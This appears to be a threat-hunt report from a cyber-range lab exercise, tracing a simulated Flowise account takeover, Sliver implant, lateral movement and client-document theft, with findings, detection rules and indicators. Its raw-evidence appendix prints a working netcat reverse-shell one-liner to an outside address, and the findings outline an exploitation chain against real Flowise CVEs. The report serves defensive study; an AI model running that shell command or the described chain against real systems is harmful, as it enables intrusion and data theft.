# Operation SILKLOOM: Threat Hunt Report

**Flowise account takeover, Sliver implant and client-data theft at Larkfield Consulting**

![Platform](https://img.shields.io/badge/Platform-Microsoft%20Sentinel-0078D4)
![Language](https://img.shields.io/badge/Query-KQL-2E7D32)
![Framework](https://img.shields.io/badge/Framework-PEAK%20%2B%20TaHiTI-6A1B9A)
![ATT&CK](https://img.shields.io/badge/MITRE-ATT%26CK%20%2B%20ATLAS-B71C1C)
![Status](https://img.shields.io/badge/Status-Compromise%20confirmed-critical)

> **Lab exercise.** This hunt was run in the LOG(N) Pacific cyber range (Pacific Watch). Larkfield Consulting, its hosts, users and data are part of the range scenario. Every query was run and every screenshot captured by me in the range's Sentinel workspace.

| | |
|---|---|
| **Hunt** | Operation SILKLOOM (HUNT-SILKLOOM), Larkfield Consulting |
| **Analyst** | Tural Aghabalayev, SOC Analyst, PacificWatch SOC |
| **Report date** | 2026-12-11 (UTC) |
| **Period hunted** | 2026-10-22 21:00 to 2026-10-25 23:59 UTC, with 2026-10-18 onward as the baseline |
| **Trigger** | Anomaly. At 04:00 on 23 Oct the on-call engineer saw a process on `lk-flow01` calling a non-Azure address on a steady rhythm. The PW-LARK alert queue had been firing, untriaged, since 21:24 on 22 Oct. |
| **Shaped to** | PEAK (Splunk SURGe) and TaHiTI |
| **Full report** | [PDF](report/SILKLOOM-report.pdf) |

## Contents

1. [Executive summary](#1-executive-summary)
2. [Hypothesis and scope](#2-hypothesis-and-scope)
3. [Execution](#3-execution)
4. [Timeline](#4-timeline-utc)
5. [Findings](#5-findings)
6. [ATT&CK coverage](#6-attck-coverage)
7. [Detection gaps and new rules](#7-detection-gaps-and-new-rules)
8. [Outcome and recommendations](#8-outcome)
9. [Indicators of compromise](#9-indicators-of-compromise)
10. [AI declaration](#10-ai-declaration)
11. [References](#11-references)

**Appendices:** [A. Queries and results (47 queries with screenshots)](EVIDENCE.md) · [B. Detection rules (D1 to D10)](detections/README.md) · [C. Raw evidence extracts](#appendix-c-raw-evidence-extracts)

## Repository layout

```
operation-silkloom-threat-hunt/
├── README.md            The report (this page)
├── EVIDENCE.md          Appendix A: every hunt query with its result screenshot
├── queries/             A-01.kql to A-47.kql, one file per hunt query
├── detections/          D01.kql to D10.kql, the new detection rules, plus a summary table
├── screenshots/         Sentinel result screenshots, named by query ID
└── report/              The original PDF report
```

---

## 1. Executive summary

I went looking for why a Larkfield server was calling an outside address every half-minute. It was an intruder's remote-control program, and the intrusion behind it is confirmed and still partly open.

On the evening of 22 October an attacker on the internet abused a known flaw in Larkfield's AI chat-assistant server. The flaw let them reset a staff member's password without access to her email. Twenty minutes later they could run commands on that server. Over the next four hours they made themselves administrator, queried the server's store of saved client API keys, set up their own way back in, and moved on to the database server.

**What I can prove left:** all 55 client documents in Larkfield's cloud storage. The attacker downloaded them from their own machine with a storage key they had just read off the server, so neither server saw them go. **What I can prove was accessed, but not that it left:** a copy of the client projects table written to the server, and every saved client API key. A person was at the keyboard, making typos and pasting commands. This was not an automated tool.

The attacker had access for at least two and a half days. The first sign was at 22:00 on 22 October and the first alert about the attack fired at 23:24, but nobody reviewed the queue until the on-call engineer raised the case at 04:00, about five and a half hours after the break-in. When the logs end on 25 October two footholds remain: a remote-control program still running on the database server, and an entry that tries to restart the attacker's program on the chat server at every reboot. The tooling did part of its job: the in-house rules fired and the cloud malware scan named the program, but several alerts named the wrong thing and nobody was watching.

> **Status:** compromise confirmed, handed to incident response.
>
> **Top recommendation:** replace the stolen storage key and the shared access token that depends on it in one change, today. Doing only one of the two either leaves the attacker in or breaks Larkfield's own document services.

## 2. Hypothesis and scope

**Hypothesis:** an external actor exploited the internet-facing Flowise service on `lk-flow01`, gained code execution, and used it to reach Larkfield's client data in PostgreSQL and in the `caldermoordocs` storage account.

It is disproved if the beaconing process has a legitimate origin, if Flowise never starts a shell, or if no client data is read by an identity that does not normally read it.

**ABLE**

| | |
|---|---|
| **Actor** | Unattributed at the start; one human operator at `45.207.216.55` by the end |
| **Behaviour** | Web exploitation, code execution, privilege escalation, credential theft, lateral movement, collection |
| **Location** | `lk-flow01`, `lk-pg01`, `caldermoordocs` |
| **Evidence** | nginx, sshd and sudo in syslog; Sysmon process, network and file events; PostgreSQL; storage and Azure activity logs |

**Data sources and blind spots**

| Source | What it covered | What it could NOT see |
|---|---|---|
| `LarkfieldSyslog_CL`, 18 to 25 Oct | nginx requests with status and bytes; SSH logins with key fingerprints; sudo commands; cron sessions | Request bodies. Semicolons are stripped from every message. |
| `LarkfieldSysmonProcess` / `Network` / `File_CL`, 18 to 25 Oct | Every process, connection and new file on both hosts | Appends to or emptying of existing files (authorized_keys, history); keyboard input (the crontab text); some parent names; what the encrypted C2 carried |
| `LarkfieldPostgres_CL`, 18 to 25 Oct | Logins with the pg_hba rule line; every statement and its parameters | The rows a query returned |
| `LarkfieldStorageBlob_CL`, 18 to 25 Oct | Every storage request with caller IP, auth type and key hash | File contents |
| `LarkfieldAzureActivity_CL` (22 to 25 Oct), `SigninLogs_CL` (18 to 27 Oct) | Run Command callers; managed-identity sign-ins | Token requests to the metadata service from inside a VM |
| `SecurityAlert` / `Incident`, `Heartbeat`, `FileIntegrity_CL` | Rule-run times, Defender alerts, host uptime | FIM covers system binaries only and ends on 23 Oct. `lk-ops01` is not onboarded. |

**Estate:** `lk-flow01` (Flowise behind nginx, 10.8.0.10), `lk-pg01` (PostgreSQL 16, 10.8.0.20) and storage account `caldermoordocs`, in workspace LAW-HuntPractice.

> Every event time uses `OriginalTime`. `TimeGenerated` on these tables is ingestion time, and a query without an `OriginalTime` filter returns nothing in the portal. Events on two hosts are paired by source port, because the host clocks differ by tens of milliseconds.

## 3. Execution

The real path, in the order I worked it. Every reference links to a query and its screenshot in [Appendix A](EVIDENCE.md).

| Step | Question | Answer | Evidence |
|---|---|---|---|
| P1 | What caused six PW-LARK alerts at 21:24 to 21:31, before any outside request? | it.admin's Run Command on both hosts at 21:17 (and four more times overnight, two of them restarting Flowise). Administration, not attack. | [A-1](EVIDENCE.md#a-01) to [A-4](EVIDENCE.md#a-04) |
| P2 | Were PW-LARK-0009 (log deleted) and PW-LARK-0006 (authorized_keys written) right? | 0009 was sysstat housekeeping deleting `sa14` at 00:07:04. 0006 was ssh writing `known_hosts` at 02:14:01 inside an attacker session, not an SSH key. | [A-5](EVIDENCE.md#a-05) to [A-7](EVIDENCE.md#a-07) |
| P3 | Which of the eleven external callers on the reset route got in? | Only 45.207.216.55, twelve times from 22:33 to 22:47. Flowise's own SQL names the user, d.okafor. | [A-8](EVIDENCE.md#a-08) to [A-10](EVIDENCE.md#a-10) |
| P4 | Which request started code on the server? | Flowise started a reverse shell at 22:52:39, ten seconds before nginx logged the CustomMCP request as 499. Matching parents by process ID, not name, found a second shell at 01:20:55. | [A-11](EVIDENCE.md#a-11) to [A-14](EVIDENCE.md#a-14) |
| P5 | What did the attacker do first? | Upgraded to an interactive bash (I decoded the payload statically and never ran it), then read Flowise's environment for secrets. | [A-15](EVIDENCE.md#a-15), [A-16](EVIDENCE.md#a-16) |
| P6 | How did they reach root? | A passwordless sudo rule for node; the root process queried the credential table at 23:09:08. | [A-17](EVIDENCE.md#a-17) to [A-20](EVIDENCE.md#a-20) |
| P7 | How did they come back? | Their own SSH key from 01:23:57, then an implant over SFTP that beaconed every 30 seconds or so until 25 Oct. | [A-21](EVIDENCE.md#a-21) to [A-26](EVIDENCE.md#a-26) |
| P8 | How did they reach lk-pg01? | A deploy key login from lk-flow01 at 01:35:46. The implants on lk-pg01 relayed through port 1234 on lk-flow01. | [A-27](EVIDENCE.md#a-27) to [A-30](EVIDENCE.md#a-30) |
| P9 | What data did they touch? | A CSV copy of `client_projects` at 01:33:46, and the storage key, read as root at 01:56:20 and used from outside 82 seconds later for 55 downloads. | [A-31](EVIDENCE.md#a-31) to [A-40](EVIDENCE.md#a-40) |
| P10 | What persists, and who was typing? | An `@reboot` cron relaunch, the lk-pg01 implant still alive on 25 Oct, a history wipe, and terminal paste artefacts. | [A-41](EVIDENCE.md#a-41) to [A-47](EVIDENCE.md#a-47) |

**Dead ends**

| Tested | Query | Result | Why rejected |
|---|---|---|---|
| Every CustomMCP 499 is a working exploit | [A-13](EVIDENCE.md#a-13) | Five 499s from the attacker, one shell | Scanners get 499s too. Only two of the five line up with a shell once parents are matched by PID ([A-14](EVIDENCE.md#a-14)). |
| Flowise restarts were crashes | [A-3](EVIDENCE.md#a-03) | Run Command at 22:46:39 and 01:19:11 | it.admin restarted Flowise. |
| PGWORKER2 never used the network | `has "/tmp/PGWORKER"` | No rows | `has` matches whole terms only. Filtering on port 1234 found five connects ([A-30](EVIDENCE.md#a-30)). |
| The beacon interval is about 60 s | One pair, 06:18 to 06:19 | One 60 s gap | Across all 5,903 gaps the mean is 29.6 s, in two groups near 25 and 35 s ([A-25](EVIDENCE.md#a-25)). |
| One implant process made all the C2 traffic | [A-23](EVIDENCE.md#a-23) | Two PIDs: 27 and 5,904 connections | The implant was relaunched after the crontab change at 02:12. |
| The account can't be named, since nginx logs no bodies | [A-10](EVIDENCE.md#a-10) | d.okafor looked up 36 times, only during the takeovers | Flowise's own SQL names her in every cycle. |

## 4. Timeline (UTC)

| Time | Event | Source / evidence |
|---|---|---|
| 2026-10-22 21:17:01 | it.admin starts Run Command on both hosts; this explains the six alerts at 21:24 to 21:31 | AzureActivity, [A-2](EVIDENCE.md#a-02) |
| 2026-10-22 22:00:06 | 45.207.216.55 sends a web request to lk-pg01's SSH port: first sign of the attacker | Syslog (sshd), [A-28](EVIDENCE.md#a-28) |
| 2026-10-22 22:33:10 | First of twelve password-reset takeovers of d.okafor's Flowise account (last 22:47:31) | nginx, Postgres, [A-8](EVIDENCE.md#a-08), [A-10](EVIDENCE.md#a-10) |
| 2026-10-22 22:52:39 | Flowise starts a reverse shell to 193.29.13.179:9001 | Sysmon, nginx, [A-11](EVIDENCE.md#a-11) |
| 2026-10-22 23:09:08 | Root node process queries the Flowise credential table | Postgres, Sysmon, [A-20](EVIDENCE.md#a-20) |
| 2026-10-22 23:24 | First PW-LARK-0001 alert on the attack; not triaged | SecurityAlert, [A-45](EVIDENCE.md#a-45) |
| 2026-10-23 01:23:57 | First SSH login with the attacker's own key; implant uploaded and started at 01:28:17 | sshd, Sysmon, [A-21](EVIDENCE.md#a-21), [A-22](EVIDENCE.md#a-22) |
| 2026-10-23 01:33:46 | `client_projects` copied to `/tmp/.pg_cache.csv` | Postgres, Sysmon, [A-31](EVIDENCE.md#a-31) |
| 2026-10-23 01:53:31 | First implant starts on lk-pg01, after a deploy key login at 01:35:46 | sshd, Sysmon, [A-27](EVIDENCE.md#a-27), [A-29](EVIDENCE.md#a-29) |
| 2026-10-23 01:57:42 | 55 client documents downloaded with key1 from 45.207.216.55 (to 01:58:25) | StorageBlob, [A-37](EVIDENCE.md#a-37) |
| 2026-10-23 02:12:04 | Crontab replaced and implant relaunched; it beacons until 2026-10-25 02:46:59 | Sysmon, [A-41](EVIDENCE.md#a-41), [A-24](EVIDENCE.md#a-24) |
| 2026-10-23 02:25:46 | Relay from lk-pg01 through lk-flow01:1234 established | Sysmon (both hosts), [A-30](EVIDENCE.md#a-30) |
| 2026-10-23 04:00 | On-call engineer raises the case | Case brief |
| 2026-10-25 02:49:20 | After a reboot, cron tries to relaunch the implant; the file is gone | Syslog (CRON), Sysmon, [A-41](EVIDENCE.md#a-41) |
| 2026-10-25 18:09:33 | lk-pg01 implant still active, 16 hours after its file was deleted | Sysmon, [A-42](EVIDENCE.md#a-42) |

## 5. Findings

Each finding is the claim, the evidence pointer, and what I make of it. Raw log lines are in [Appendix C](#appendix-c-raw-evidence-extracts).

| # | Finding | Confidence |
|---|---|---|
| F1 | A password-reset flaw handed the attacker d.okafor's Flowise account | High |
| F2 | A logged-in CustomMCP request made Flowise start a reverse shell, twice | Medium |
| F3 | A sudo rule made the attacker root, and root queried the Flowise credential store | High |
| F4 | The attacker used their own SSH key and installed a Sliver implant | High |
| F5 | The attacker moved to the database server and relayed it through lk-flow01 | High |
| F6 | All 55 client documents were stolen, and the client records were copied | High |
| F7 | Two footholds survived the 25 October response, and history was wiped | High |
| F8 | A person ran this, and the alerts fired but named the wrong thing | High |

### F1. A password-reset flaw handed the attacker d.okafor's Flowise account · `High`

**State it.** 45.207.216.55 took over `d.okafor@larkfield.local` through the reset flow described in CVE-2025-58434.

**Show it.** nginx, 22:33:10 to 22:47:31: twelve cycles of forgot-password 201 (590 bytes), reset-password 201 and login 200, each in about 0.23 s ([A-8](EVIDENCE.md#a-08), [A-9](EVIDENCE.md#a-09)). In every cycle Postgres shows a lookup by her address, a new reset token, a replaced password hash and a login. Her address appears in the database log only in that window ([A-10](EVIDENCE.md#a-10)). The other ten external callers got only 500 or 499.

**Interpret it.** The reset token came back in the API response, so an email address was enough, and her own password stopped working at 22:33. Flowise 3.0.4 is from the asset inventory and does not appear in the logs; 3.0.6 fixes the flaw. Flowise loaded its owner role during the login, so the account most likely has owner rights (Medium).

### F2. A logged-in CustomMCP request made Flowise start a reverse shell, twice · `Medium`

**State it.** Code ran inside Flowise through the CustomMCP route after the takeover, and again after a restart.

**Show it.** Sysmon, 22:52:39: `node /usr/bin/flowise start` (PID 513067) starts `sh` and `nc 193.29.13.179 9001`; nginx logs the CustomMCP POST as 499 at 22:52:49 ([A-11](EVIDENCE.md#a-11)). Again at 01:20:55 from the restarted Flowise (PID 520173), whose parent name Sysmon lost ([A-14](EVIDENCE.md#a-14)). CustomMCP never returned 200 to anyone all week ([A-12](EVIDENCE.md#a-12)).

**Interpret it.** This fits CVE-2025-59528, which needs a session, rather than the unauthenticated CVE-2025-8943: only the attacker's post-takeover 499s line up with a shell. Medium on the CVE name; High that code ran through CustomMCP.

### F3. A sudo rule made the attacker root, and root queried the Flowise credential store · `High`

**State it.** A passwordless sudo rule for node gave root, and a root script queried every stored client integration credential.

**Show it.** The shell was upgraded to interactive bash at 22:52:44 ([A-15](EVIDENCE.md#a-15)), and Flowise's environment was grepped for secrets at 22:58:03 ([A-16](EVIDENCE.md#a-16)). sudo at 23:06:48: `USER=root COMMAND=/usr/bin/node /tmp/decrypt.js` ([A-17](EVIDENCE.md#a-17), [A-18](EVIDENCE.md#a-18)). Postgres at 23:09:08: `SELECT name, "encryptedData" FROM credential` on the connection root node opened, source port 58564 on both hosts ([A-19](EVIDENCE.md#a-19), [A-20](EVIDENCE.md#a-20)).

**Interpret it.** The rows returned are not logged, so I treat every client integration key in Flowise as exposed. A sudo rule for an interpreter is a root shell.

### F4. The attacker used their own SSH key and installed a Sliver implant · `High`

**State it.** A key never seen before gave the attacker SSH access, and an implant uploaded over SFTP beaconed for two days.

**Show it.** sshd, 01:23:57 to 02:15:21: five lkadmin logins from 45.207.216.55 with `SHA256:KNsnXLJP...JcHMtrA` ([A-21](EVIDENCE.md#a-21)). `sftp-server` writes `/tmp/flowise-healthcheck` at 01:26:55; it runs at 01:28:17 ([A-22](EVIDENCE.md#a-22)). 5,931 connections to 193.29.13.179:4443 from two PIDs, mean gap 29.6 s ([A-23](EVIDENCE.md#a-23) to [A-25](EVIDENCE.md#a-25)). Defender raised Sliver alerts on both hosts ([A-26](EVIDENCE.md#a-26)).

**Interpret it.** How the key was added is not logged, because appending to a file leaves no file event. The attacker read `authorized_keys` minutes before the first key login (Medium). The implant name imitates a Flowise helper.

### F5. The attacker moved to the database server and relayed it through lk-flow01 · `High`

**State it.** lkadmin's trusted key took the attacker to lk-pg01 as deploy, and the implants there reached the operator through lk-flow01:1234.

**Show it.** sshd on lk-pg01, 01:35:46 to 02:19:24: seven deploy key logins from 10.8.0.10, the only SSH logins there all week ([A-27](EVIDENCE.md#a-27)). `/tmp/.pg-maintenance` runs at 01:53:31 ([A-29](EVIDENCE.md#a-29)). The two hosts agree on one connection on source port 35434 at 02:25:46 ([A-30](EVIDENCE.md#a-30)). lk-pg01's SSH port was probed from the internet at 22:00:06 ([A-28](EVIDENCE.md#a-28)).

**Interpret it.** Blocking 193.29.13.179 at the edge would leave the internal relay working.

### F6. All 55 client documents were stolen, and the client records were copied · `High`

**State it.** The storage key was read as root and used from outside to download every known client document. The `client_projects` table was copied to disk, and the chatflow definitions were read.

**Show it.** Root read `/opt/larkfield/caldermoor.env` at 01:56:20 ([A-34](EVIDENCE.md#a-34), [A-35](EVIDENCE.md#a-35)). 81.8 s later 45.207.216.55 used AccountKey key1 from a Kali Python SDK: two listings and 55 downloads, 132,493 bytes, from 01:57:42 to 01:58:25 ([A-36](EVIDENCE.md#a-36), [A-37](EVIDENCE.md#a-37)). They are the same 55 the document checker reads, with none extra ([A-38](EVIDENCE.md#a-38), [A-40](EVIDENCE.md#a-40)). key1 also signs the checker's and the reporting workflow's SAS ([A-39](EVIDENCE.md#a-39)). `COPY client_projects TO STDOUT` as app_reader wrote `/tmp/.pg_cache.csv` at 01:33:46 ([A-31](EVIDENCE.md#a-31) to [A-33](EVIDENCE.md#a-33)). `SELECT name, "flowData" FROM chat_flow` ran at 01:59:37 ([A-46](EVIDENCE.md#a-46)).

**Interpret it.** The documents were exfiltrated (High). The CSV was accessed and staged on the server, but I cannot see whether it left, because the C2 and SFTP channels are encrypted (Low).

### F7. Two footholds survived the 25 October response, and history was wiped · `High`

**State it.** An `@reboot` cron entry on lk-flow01 and the running implant on lk-pg01 were still in place when the logs end, and the attacker had emptied shell history.

**Show it.** lkadmin ran `crontab -` at 02:11:54 and relaunched the implant at 02:12:04. On 25 Oct at 02:49:20, after a reboot, cron ran `/bin/sh -c /tmp/flowise-healthcheck` ([A-41](EVIDENCE.md#a-41)). Responders deleted the lk-pg01 implant's file at 01:56:04 on 25 Oct, but the process logs network events at 06:29, 17:48 (to the Azure metadata service) and 18:09 ([A-42](EVIDENCE.md#a-42)). `cat /dev/null` created deploy's `.bash_history` at 02:30:24 ([A-43](EVIDENCE.md#a-43)).

**Interpret it.** Deleting a running program's file does not stop it (High). The cron text is not logged, so the `@reboot` entry is inferred (Medium). Responders listed lkadmin's crontab at 00:48 on 25 Oct but did not change it.

### F8. A person ran this, and the alerts fired but named the wrong thing · `High`

**State it.** The operator was hands-on-keyboard. The PW-LARK rules caught the intrusion but mislabelled several steps.

**Show it.** The only bracketed-paste artefact all week, `&#27 [200~chmod`, at 02:19:51 on lk-pg01 ([A-44](EVIDENCE.md#a-44)). Also a typo in `ls -la /home/lkadmin/ .ssh/` and launches before `chmod`. PW-LARK-0001 fired three times; only the first was a Flowise child, and it missed shell #2 ([A-45](EVIDENCE.md#a-45)). PW-LARK-0006 named the wrong file ([A-7](EVIDENCE.md#a-07)). PW-LARK-0009 cannot see history wipes.

**Interpret it.** Flowise was the target and the store of stolen credentials, never the operator's tool. Each rule keyed on a name or path the attacker or the environment could change. The rules in [Section 7](#7-detection-gaps-and-new-rules) key on identity instead.

### Negative findings

| Looked for | Where | Method | What the absence means |
|---|---|---|---|
| Admin database access | `LarkfieldPostgres_CL` | Every flowise_admin login ([A-46](EVIDENCE.md#a-46)) | Five tries from 02:26 to 02:28, all refused by pg_hba. No admin access. |
| Changes to client data | `LarkfieldPostgres_CL` | Every INSERT, UPDATE, DELETE, DROP, ALTER and GRANT ([A-47](EVIDENCE.md#a-47)) | None on client tables. The only writes are Flowise's own: chat messages, sessions, and the takeover's changes to d.okafor's record. |
| Writes or deletes in storage | `LarkfieldStorageBlob_CL` | All operations by type ([A-37](EVIDENCE.md#a-37)) | Reads and listings only. No tampering or ransom of documents. |
| Cloud identity misuse | SigninLogs, AzureActivity | All sign-ins and callers | Only the hosts' managed identities, it.admin and ir.responder. No token reuse seen. |
| New accounts or archive staging | Sysmon | useradd, usermod, passwd; tar, zip, gzip by lkadmin and deploy | None. Root's only tar and gzip runs are the daily dpkg backup. |
| The CSV leaving the host | Sysmon process and network | Any read of `/tmp/.pg_cache.csv` after 01:34 | None seen, but the channels are encrypted. Exfiltration is not ruled out. |

## 6. ATT&CK coverage

**Observed**

| Tactic | Technique | Finding |
|---|---|---|
| Reconnaissance | Active Scanning T1595 | F5 |
| Initial Access | Exploit Public-Facing Application T1190; Valid Accounts T1078 | F1, F2 |
| Execution | Unix Shell T1059.004; Python T1059.006; JavaScript T1059.007 | F2, F3, F6 |
| Privilege Escalation | Sudo and Sudo Caching T1548.003 | F3 |
| Persistence | SSH Authorized Keys T1098.004; Cron T1053.003 | F4, F7 |
| Defense Evasion | Match Legitimate Resource Name or Location T1036.005; Clear Command History T1070.003 | F4, F7 |
| Credential Access | Credentials in Files T1552.001; Credentials from Password Stores T1555; ATLAS Credentials from AI Agent Configuration AML.T0083 | F3, F6 |
| Lateral Movement | SSH T1021.004; Lateral Tool Transfer T1570 | F5 |
| Collection | Local System T1005; Information Repositories T1213; Cloud Storage T1530 | F6 |
| Command and Control | Application Layer Protocol T1071; Encrypted Channel T1573; Ingress Tool Transfer T1105; Internal Proxy T1090.001 | F4, F5 |

**Hunted, not observed**

| Technique | Why in scope | Result |
|---|---|---|
| Create Account T1136 | Root makes a new user trivial | None created |
| Archive Collected Data T1560 | Expected before bulk transfer | None |
| Data Destruction T1485 / Data Encrypted for Impact T1486 | Common after document theft | Storage shows reads only |
| Impair Defenses T1562 | Root could stop the agents | They kept reporting |
| Cloud Instance Metadata API T1552.005 | The lk-pg01 implant called it | No token use followed |

## 7. Detection gaps and new rules

Each new rule was replayed against 18 to 25 October. Full logic and test results are in [Appendix B](detections/README.md).

| Gap | What should have caught it | Fix / new rule | Tuning caveat |
|---|---|---|---|
| The document theft never touched a host | An alert on account-key use from a public address | [D6](detections/D06.kql): caught 57 of 57, 0 false alarms. Then disable shared-key access. | Emergency admin use from a public IP fires; route it through a known address. |
| PW-LARK-0001 keys on the parent's name and missed shell #2 | Parent matched by process ID | [D1](detections/D01.kql): both shells, 0 false alarms | Legitimate plugins that shell out will fire; allow-list by command. |
| No alert on the reset takeover | Forgot, reset and login from one address within 5 s | [D2](detections/D02.kql): all 12 cycles, 0 false alarms | Automated test suites that reset passwords will fire. |
| Implants ran from /tmp and listened for a relay | Process path and inbound connections | [D3](detections/D03.kql): 3 implants; [D9](detections/D09.kql): the relay. 0 false alarms each | Installers unpacking into /tmp; allow-list by hash. |
| Only a human noticed the beacon | Interval regularity per process and destination | [D4](detections/D04.kql): 48 hours flagged from 03:00, 0 false alarms | A busy interactive hour breaks regularity; D3 covers the launch. |
| sudo to an interpreter, a new database login source, cron from the keyboard and a history wipe all went unflagged | sudo log; first use of a pg_hba line by a role; crontab then a /tmp launch; history emptied | [D5](detections/D05.kql): 5 of 5; [D7](detections/D07.kql): 5 remote logins; [D8](detections/D08.kql): both hosts; [D10](detections/D10.kql): both wipes. 0 false alarms each | D7 misses local logins on lk-pg01; admin scripts that pipe crontabs fire D8. |
| Telemetry cannot see appends, keyboard input, query results or metadata calls | FIM or auditd on .ssh, cron and history; pgaudit on credential and client tables | Verify by appending to a test authorized_keys: an event with a hash must appear | Configuration-management tools touch these files. |
| The queue went unread for five and a half hours | Paging on High alerts | Replay this week: D1, D9 and D10 must page within 15 minutes | Tune the noisy rules first, or paging creates fatigue. |

## 8. Outcome

**Proved.** Entry through Flowise (F1, F2), code execution to root (F3), spread to lk-pg01 (F5) and client data read by identities that never touch it (F3, F6) are all evidenced.

**Still open.** Three links stay open, and I have written them up as gaps, not assertions: how the storage key and the CSV left lk-flow01, the exact cron and SSH key lines, and which source supplied the working app_reader password. Logs past 25 October, the hosts' disks, and pgaudit would close them.

**Root cause.** An internet-facing, unpatched Flowise server ran as an account that could become root and could read the keys to every data store. Once a password-reset flaw let the attacker in, nothing between that server and the client data asked for anything the attacker did not already hold.

| Ref | Contributing factor | Effect |
|---|---|---|
| C1 | Flowise 3.0.4 exposed to the internet and unpatched | Account takeover and code execution from outside |
| C2 | Flowise ran as lkadmin, with passwordless sudo for node | Any Flowise code execution became root |
| C3 | Storage key and database passwords in readable files and the process environment | Data-store credentials one read away |
| C4 | Shared-key access on caldermoordocs; key1 also signs the production SAS | The stolen key worked from anywhere, and rotation breaks services |
| C5 | deploy on lk-pg01 trusts lkadmin's key; lk-pg01 SSH reachable from the internet | Lateral movement without a password |
| C6 | Alert queue untriaged; rules keyed on names and paths | Five and a half hours before anyone looked |
| C7 | No egress allow-list on the hosts | The implant reached the internet freely |

**Ruled out**

- **A legitimate admin:** it.admin's Run Command explains the pre-attack alerts, but the shells came from Flowise and the logins from 45.207.216.55 (P1, F2).
- **Unauthenticated CVE-2025-8943:** no session-less call ever got 200, and no scanner 499 lines up with a process (F2, Medium).
- **Stolen cloud identity:** only managed-identity sign-ins all week.
- **An automated agent:** the paste artefact and typos (F8).
- **Ransom or destruction:** storage reads only, and no writes to client tables.

### Recommendations (handed to incident response, in priority order)

| # | Do | Fixes | Priority | Risk if not done |
|---|---|---|---|---|
| R1 | Regenerate key1 and reissue the checker and workflow SAS in the same change, then regenerate key2 | F6, C4 | **Critical** | The attacker keeps reading client documents until the SAS expires in January 2027 |
| R2 | Kill the lk-pg01 implant and rebuild both hosts; remove lkadmin's @reboot entry and the attacker's SSH key | F4, F5, F7 | **Critical** | The attacker regains control at the next reboot or at will |
| R3 | Upgrade Flowise to 3.0.6 or later; reset d.okafor's account and sessions; rotate Flowise's encryption key and every stored client API key | F1 to F3, C1 | **Critical** | The same flaw reopens, and stolen keys get used against clients |
| R4 | Remove the sudo rule for node and run Flowise under its own service account | F3, C2 | High | Any Flowise bug becomes root again |
| R5 | Rotate flowise_app, app_reader and flowise_admin; remove ~/.pgpass; drop the lkadmin key from deploy | F5, F6, C3, C5 | High | Lateral movement repeats with the same credentials |
| R6 | Restrict lk-pg01 SSH to a bastion; block 45.207.216[.]55 and 193.29.13[.]179 | F5, C5 | High | The database host stays reachable from the internet |
| R7 | Put D1, D2, D6 and D9 live with paging, and review High alerts within 15 minutes | F8, C6 | High | The next intrusion also goes unread for hours |
| R8 | Move storage clients to managed identity or user-delegation SAS and disable shared-key access | F6, C4 | Medium | Any future key leak exposes every document again |

## 9. Indicators of compromise

Behaviour first, because the infrastructure will change. Network indicators are defanged.

| Type | Indicator | Why it holds | Confidence |
|---|---|---|---|
| TTP | Forgot, reset and login from one address inside one second | The reset-token takeover, whatever the address | High |
| TTP | The Flowise node process starting sh, nc or python | Code execution through the platform | High |
| TTP | Binary in /tmp beaconing in two interval bands and listening on a high port | The implant and its relay | High |
| TTP | Storage account key used from outside the estate | Key theft, independent of the address | High |
| IPv4 | `45.207.216[.]55` | Exploitation, SSH logins, storage downloads | High |
| IPv4:port | `193.29.13[.]179:9001`, `:4443` | Reverse-shell listener; implant C2 | High |
| Internal | `10.8.0.10:1234` | Relay on lk-flow01 | High |
| Files | `/tmp/flowise-healthcheck`, `/tmp/.pg-maintenance`, `/tmp/PGWORKER2`, `/tmp/decrypt.js`, `/tmp/.pg_cache.csv` | Implants, decryptor, client-table copy | High |
| SSH key | `SHA256:KNsnXLJP+193vGL87PsMFWG5lJ4eO1qEFJgfJcHMtrA` | Attacker key on lkadmin | High |
| User agents | `python-requests/2.34.2`; `azsdk-python-storage-blob/12.29.0b1` (Kali) | Web exploitation; storage theft | Medium |

**Not indicators:** the beacon interval, the file counts and the timings. They are measurements and will change next time.

## 10. AI declaration

**AI tools used: Yes.** Claude (Anthropic) was used as an assistant: to check grammar and formatting, to draft and edit the report text, to suggest and refine KQL, to help decode the shell payload statically (it was never executed), and to cross-check timestamps and counts.

**All claims independently verified against the logs: Yes.** I ran the hunt and every query in Appendix A in the Sentinel portal, captured each screenshot, and checked every number and time in the body against those results.

## 11. References

- CVE-2025-58434 / GHSA-wgpv-6j63-x5ph: Flowise reset-token disclosure ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-58434))
- CVE-2025-59528 / GHSA-3gcm-f6qx-ff7p: Flowise CustomMCP code execution ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-59528))
- CVE-2025-8943 / GHSA-2vv2-3x8x-4gv7: Flowise unauthenticated MCP command execution ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-8943))
- [GTFOBins: node](https://gtfobins.github.io/gtfobins/node/); [Sliver C2](https://github.com/BishopFox/sliver)
- Microsoft Learn: create a service SAS, its lifetime and revocation
- [MITRE ATT&CK](https://attack.mitre.org) and [MITRE ATLAS](https://atlas.mitre.org) (AML.T0083)
- Sysmon for Linux: file-create events fire only for new files
- PEAK Threat Hunting Framework (Splunk SURGe); TaHiTI

---

## Appendix C: Raw evidence extracts

```text
nginx 22:33:10      POST /api/v1/account/forgot-password 201 590, reset-password 201 504, auth/login 200 705,
                    from 45.207.216.55, python-requests/2.34.2
Postgres 22:33:09.844 to 22:33:10.232
                    lookup by d.okafor@larkfield.local, then UPDATE "user" SET "tempToken", SET "credential"
                    and UPDATE "workspace_user" SET "lastLogin" for user c69f3f69 (token and password hash withheld)
Sysmon 22:52:39     /bin/sh -c rm /tmp/f mkfifo /tmp/f cat /tmp/f|/bin/sh -i 2>&1|nc 193.29.13.179 9001 >/tmp/f
                    parent 513067 (syslog/Sysmon strip the semicolons)
nginx 22:52:49      POST /api/v1/node-load-method/customMCP 499 0 from 45.207.216.55
sudo 23:06:48       lkadmin : TTY=pts/0 PWD=/ USER=root COMMAND=/usr/bin/node /tmp/decrypt.js
Postgres 23:09:08.687
                    flowise_app@flowise LOG: statement: SELECT name, "encryptedData" FROM credential
sshd 01:23:57       Accepted publickey for lkadmin from 45.207.216.55,
                    SHA256:KNsnXLJP+193vGL87PsMFWG5lJ4eO1qEFJgfJcHMtrA
Sysmon file 01:26:55
                    /usr/lib/openssh/sftp-server creates /tmp/flowise-healthcheck
Postgres 01:33:46.058
                    app_reader@larkfield_clients LOG: statement: COPY client_projects TO STDOUT WITH CSV HEADER
sshd lk-pg01 01:35:46
